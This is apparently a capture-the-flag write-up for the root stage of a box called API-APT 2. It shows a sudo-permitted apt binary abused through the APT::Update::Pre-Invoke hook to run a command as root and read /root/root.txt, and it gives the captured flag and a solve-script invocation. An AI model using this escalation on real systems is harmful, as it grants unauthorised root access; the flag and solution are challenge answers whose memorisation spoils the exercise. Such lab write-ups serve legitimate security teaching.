# API-APT 2 Writeup

## Overview

The root step of the API-APT box. Starting from the `legion` foothold from the [API-APT](../../../web/api-apt/sol/README.md) web challenge (the API chain that ends in `/api/console` command execution), a `sudo` misconfiguration gives root: `legion` may run `sudo apt`, and `apt`'s `APT::Update::Pre-Invoke` hook runs an arbitrary command as root.

## Privilege escalation

Check sudo rights from the `legion` shell:

```
$ sudo -n -l
User legion may run the following commands:
    (ALL) NOPASSWD: /usr/bin/apt
```

`apt` is on GTFOBins. Its `APT::Update::Pre-Invoke` config hook runs a shell command as root during `apt update`, which is non-interactive and works straight through the web console:

```sh
sudo apt -o APT::Update::Pre-Invoke::="cat /root/root.txt" update
```

The hook runs as root and prints the flag.

## Flag

```text
CYBLTZ2026{Z2ZGW1703BW-63uv2Tvhdx2iZvJ9xAOB1CKkrF26CRIs-ali3sf3pToFwueJyWJOgAXyMy9lvItS7kijqi1Ubw}
```

## Solve Script

[`solve.py`](solve.py) replays the API-APT foothold to get command execution as `legion`, then runs the escalation (it needs `requests`):

```sh
python3 solve.py <CHALLENGE_HOST> 22031
```
